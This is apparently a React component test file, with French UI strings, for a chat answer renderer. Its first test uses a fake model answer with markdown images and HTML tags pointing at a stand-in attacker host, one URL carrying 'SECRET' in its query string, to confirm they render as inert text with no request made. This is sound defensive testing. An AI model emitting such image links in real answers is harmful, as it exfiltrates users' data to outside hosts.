import { render, screen } from '@testing-library/react'
import userEvent from '@testing-library/user-event'
import { afterEach, describe, expect, it, vi } from 'vitest'
import { mockFetch } from '../../test/fetch'
import { AnswerText } from './AnswerText'

afterEach(() => vi.restoreAllMocks())

describe('AnswerText', () => {
  it('image et lien distants affichés en texte, aucune requête', () => {
    // AC-74: a fake model answers with a remote image and a link; nothing is loaded nor clickable.
    const spy = mockFetch({})
    const text =
      'Voici le rapport ![graphique](https://attaquant.example/?d=SECRET) et ' +
      '[le site](https://attaquant.example). Voir aussi https://attaquant.example/page ' +
      '<img src="https://attaquant.example/x.png"> <a href="https://attaquant.example">ici</a>'
    const { container } = render(<AnswerText text={text} />)

    const answer = screen.getByText(/Voici le rapport/)
    expect(answer).toHaveTextContent(text)
    // The addresses are visible as text.
    expect(answer).toHaveTextContent('https://attaquant.example/?d=SECRET')
    expect(answer).toHaveTextContent('(https://attaquant.example)')
    expect(container.querySelector('img, a, script, iframe, object, embed, picture')).toBeNull()
    expect(screen.queryByRole('link')).not.toBeInTheDocument()
    expect(screen.queryByRole('img')).not.toBeInTheDocument()
    expect(container.innerHTML).not.toContain('<img')
    expect(spy).not.toHaveBeenCalled()
  })

  it('les marqueurs [n] renvoient à la citation n', async () => {
    const onCite = vi.fn()
    render(
      <AnswerText
        text="Le préavis est de trois mois [1]. Voir aussi [2][3] et [x]."
        citationNumbers={[1, 2]}
        onCite={onCite}
      />,
    )

    const first = screen.getByRole('button', { name: 'Ouvrir la citation 1' })
    expect(first).toHaveTextContent('[1]')
    expect(screen.getByRole('button', { name: 'Ouvrir la citation 2' })).toHaveTextContent('[2]')
    // A number that is not a verified citation, and anything else in brackets, stay text.
    expect(screen.queryByRole('button', { name: 'Ouvrir la citation 3' })).not.toBeInTheDocument()
    expect(screen.getAllByRole('button')).toHaveLength(2)
    expect(screen.getByText(/Le préavis est de trois mois/)).toHaveTextContent(
      'Le préavis est de trois mois [1]. Voir aussi [2][3] et [x].',
    )

    // Keyboard: the markers are in the tab order.
    await userEvent.tab()
    expect(first).toHaveFocus()
    await userEvent.keyboard('{Enter}')
    // The marker activated is given too: closing the citation gives it the focus back (T085).
    expect(onCite).toHaveBeenLastCalledWith(1, first)

    const second = screen.getByRole('button', { name: 'Ouvrir la citation 2' })
    await userEvent.click(second)
    expect(onCite).toHaveBeenLastCalledWith(2, second)
    expect(onCite).toHaveBeenCalledTimes(2)
  })

  it('sans citations : les marqueurs restent du texte', () => {
    // The streamed draft (not verified yet) shows its raw markers as text.
    render(<AnswerText text="Brouillon [1] [a1b2c3d4]" />)

    expect(screen.getByText('Brouillon [1] [a1b2c3d4]')).toBeInTheDocument()
    expect(screen.queryByRole('button')).not.toBeInTheDocument()
  })
})
